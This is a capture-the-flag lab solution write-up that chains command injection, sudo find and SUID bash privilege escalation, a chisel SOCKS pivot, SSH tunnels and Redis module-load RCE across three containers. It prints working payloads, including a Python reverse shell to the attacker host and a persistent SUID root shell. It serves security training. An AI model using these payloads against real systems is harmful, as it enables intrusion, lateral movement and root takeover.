# MoveForward — WRITEUP (full solution)

> ⚠️ **SPOILER.** Try to solve it before reading. Unless noted otherwise, every
> command runs from inside the `attacker` container (`docker compose exec attacker bash`).

## Recon

From the attacker you can only reach web01 (it resolves by the name `web01` on the
dmz net):

```bash
ping -c1 web01
curl -s http://web01/ | head
```

app02 and db03 don't answer — they're on networks the attacker can't see. That's
the whole point of the lab: you'll have to go through web01.

---

## Stage 1 — RCE + privesc to root on web01 (user.txt + root.txt)

### 1a. RCE via command injection

The NetTools `host` field drops straight into the shell (`ping -c1 <host>`).
Inject commands:

```bash
curl -s -G http://web01/ --data-urlencode "host=127.0.0.1; id"
```

→ `uid=33(www-data)`. You have code execution as an unprivileged user. This
foothold already gives you the **user flag** (it lives in `www-data`'s home,
`/var/www`):

```bash
curl -s -G http://web01/ --data-urlencode "host=; cat /var/www/user.txt"
# -> CTF{rce_foothold_as_www_data}
```

The **root flag**, however, is **not** reachable yet:

```bash
curl -s -G http://web01/ --data-urlencode "host=; cat /root/root.txt"
# -> Permission denied
```

Enumerate the environment and the planted hints:

```bash
curl -s -G http://web01/ --data-urlencode "host=; ip -o addr; getent hosts app02.internal"
curl -s -G http://web01/ --data-urlencode "host=; cat /var/www/html/.config/db.php"
curl -s -G http://web01/ --data-urlencode "host=; cat /var/www/.bash_history"
```

`db.php` and the shell history tell you the credentials were moved into root's
vault, and suggest running `sudo -l`.

### 1b. Privilege escalation (GTFOBins)

See what `www-data` is allowed to run as root:

```bash
curl -s -G http://web01/ --data-urlencode "host=; sudo -n -l"
```

```
User www-data may run the following commands on web01:
    (ALL) NOPASSWD: /usr/bin/find
```

`find` under sudo is a classic **GTFOBins** vector
(https://gtfobins.github.io/gtfobins/find/#sudo). In an interactive shell you
become root directly:

```bash
sudo find . -exec /bin/bash \; -quit
# id -> uid=0(root)
```

Even from the blind shell you can read the vault in one shot, using `-exec` as
root. The root flag is at `/root/root.txt`; the jump-host credentials are in
`/root/vault/credentials.txt`:

```bash
curl -s -G http://web01/ --data-urlencode \
  "host=; sudo -n find /etc/hostname -exec cat /root/root.txt /root/vault/credentials.txt \;"
```

> `CTF{r00t_via_sudo_find_gtf0b1ns}`

`credentials.txt` hands you the jump host:

```
host = app02.internal   user = deploy   pass = Deploy@2023!infra
note = db03 only listens on localhost. Tunnel through app02.
```

### Interactive shell (recommended before the privesc)

The injection gives you a blind, command-by-command shell. It's worth trading it
for a reverse shell and upgrading the TTY — web01 has `python3` installed for that.

On the attacker, start a listener:

```bash
nc -lvnp 4444
```

Via RCE, fire a Python reverse shell back to the attacker:

```bash
curl -s -G http://web01/ --data-urlencode \
  "host=; setsid python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"attacker\",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\"])' &"
```

A `/bin/sh` lands on the listener (but `tty` says *not a tty*). Upgrade it:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# then, for TAB/arrows/Ctrl-C: Ctrl-Z, and on the attacker:
stty raw -echo; fg
# and inside the session:
export TERM=xterm
```

Now `tty` shows `/dev/pts/0` and you have a usable terminal.

---

## Stage 2 — pivot into the internal net + lateral move to app02 (user.txt + root.txt)

app02 is on the `internal` net, invisible from the attacker. Use web01 as a pivot.
There's a `chisel` pre-staged on web01 (`/usr/local/bin/chisel`).

**On the attacker** — start the chisel server in reverse mode:

```bash
chisel server -p 9999 --reverse &
```

**Via RCE on web01** — fire the chisel client back to the attacker, creating a
reverse SOCKS proxy (web01 resolves the name `attacker` on the dmz):

```bash
curl -s -G http://web01/ --data-urlencode \
  "host=; setsid /usr/local/bin/chisel client attacker:9999 R:socks >/tmp/c.log 2>&1 &"
```

Now the attacker has a SOCKS5 proxy on `127.0.0.1:1080` that reaches into the
internal net. proxychains is already configured for that port. Scan app02
**through the pivot** — SSH is not on 22:

```bash
proxychains4 nmap -sT -Pn -p 22,2222 -n app02.internal
# 22/tcp   closed
# 2222/tcp open      <- sshd moved ports
```

Pivot over SSH to app02, on **port 2222**:

```bash
proxychains4 sshpass -p 'Deploy@2023!infra' \
  ssh -p 2222 -o StrictHostKeyChecking=no deploy@app02.internal
```

Inside app02, as `deploy`, grab the user flag:

```bash
cat ~/user.txt
```

> `CTF{lateral_movement_reused_creds}`

### Privesc on app02 (GTFOBins, SUID)

The root flag and the hints for the next hop live in `/root/` — out of reach as
`deploy`. Look for SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
# -> /bin/bash has the SUID bit
```

SUID `bash` is a **GTFOBins** vector
(https://gtfobins.github.io/gtfobins/bash/#suid): `-p` preserves the root euid.

```bash
bash -p
id          # uid=1000(deploy) euid=0(root)
cat /root/root.txt      # root flag
cat /root/NOTES.txt     # hints for the next hop
```

> `CTF{r00t_via_suid_bash_gtf0b1ns}`

`NOTES.txt` (terse) reveals: **dbadmin / R3dis!backup#2023** on `db03.restricted`,
and `local redis :6379`.

---

## Stage 3 — reach db03 + privesc via Redis (user.txt + root.txt)

db03 is only reachable from app02 (the `restricted` net). Chain the tunnels to
reach db03's SSH.

**Terminal B** — bring db03's SSH (port 22) back to the attacker, through app02:

```bash
proxychains4 sshpass -p 'Deploy@2023!infra' \
  ssh -p 2222 -o StrictHostKeyChecking=no -N \
  -L 2223:db03.restricted:22 deploy@app02.internal
```

Now `attacker:2223` → `db03:22` (app02 listens for SSH on 2222; `2223` is just the
local listener on the attacker). Leave it open.

**Terminal C** — log into db03 as `dbadmin`:

```bash
sshpass -p 'R3dis!backup#2023' \
  ssh -o StrictHostKeyChecking=no -p 2223 dbadmin@127.0.0.1
```

You are `dbadmin` (non-root). Grab the user flag in your home:

```bash
cat ~/user.txt
# -> CTF{foothold_db03_leaked_creds}
```

The root flag is at `/root/root.txt`. Enumerate local services — there's a
**Redis on `127.0.0.1:6379`, no auth, running as root**:

```bash
ss -ltnp | grep 6379
redis-cli ping            # PONG, no password asked
```

### Privesc via Redis module-load RCE → root

With Redis running as root and `MODULE LOAD` enabled, load a malicious module that
adds a `system.exec` command — direct command execution as root. The module source
is already on the box (`~/redis-rce/`), with `gcc` and `redismodule.h` pinned to
Redis 7.0.15; just compile it:

```bash
cd ~/redis-rce
make                                   # builds module.so
redis-cli module load "$PWD/module.so"
redis-cli system.exec "id"             # uid=0(root)
redis-cli system.exec "cat /root/root.txt"
```

> `CTF{redis_m0dule_load_rce_as_r00t}`

(Redis 7 blocks `MODULE LOAD` by default; here the config carries the misconfig
`enable-module-command yes`, which is what makes the RCE possible. For a
persistent root shell: `redis-cli system.exec "cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash"` then `/tmp/rootbash -p`.)

---

## Chain summary

```
attacker ──http──► web01 (RCE www-data=user ──GTFOBins privesc──► root)   # user.txt + root.txt
attacker ◄─reverse SOCKS (chisel)─ web01            # enters the internal net
attacker ──scan via pivot──► app02:2222             # sshd off port 22
attacker ──proxychains ssh -p 2222──► app02 (deploy=user ──SUID bash──► root + db03 creds)   # user.txt + root.txt
attacker ──ssh -L 2223──► app02 ──► db03:22         # chain to db03's SSH
attacker ──ssh dbadmin@db03──► (dbadmin=user; root loopback Redis ──MODULE LOAD RCE──► root)   # user.txt + root.txt
```

## Advanced variant (one-liner with ProxyJump)

Instead of terminals B+C, an interactive shell on `dbadmin@db03` in a single
command, chaining ProxyCommand under proxychains (then run the Redis exploit):

```bash
proxychains4 sshpass -p 'R3dis!backup#2023' ssh -o StrictHostKeyChecking=no \
  -o ProxyCommand="sshpass -p 'Deploy@2023!infra' ssh -p 2222 -o StrictHostKeyChecking=no -W %h:%p deploy@app02.internal" \
  dbadmin@db03.restricted
```

## Techniques practiced

- Command injection → RCE
- GTFOBins privilege escalation: `sudo`/`find` (web01) and SUID `bash -p` (app02)
- Redis RCE: module load (`system.exec`) on a root, no-auth Redis on loopback (db03)
- Credential reuse / lateral movement over SSH
- Service discovery on a non-standard port (sshd on 2222) by scanning through the pivot
- Reverse SOCKS pivot (chisel) + proxychains
- `ssh -L` and tunnel chaining to reach an isolated internal host
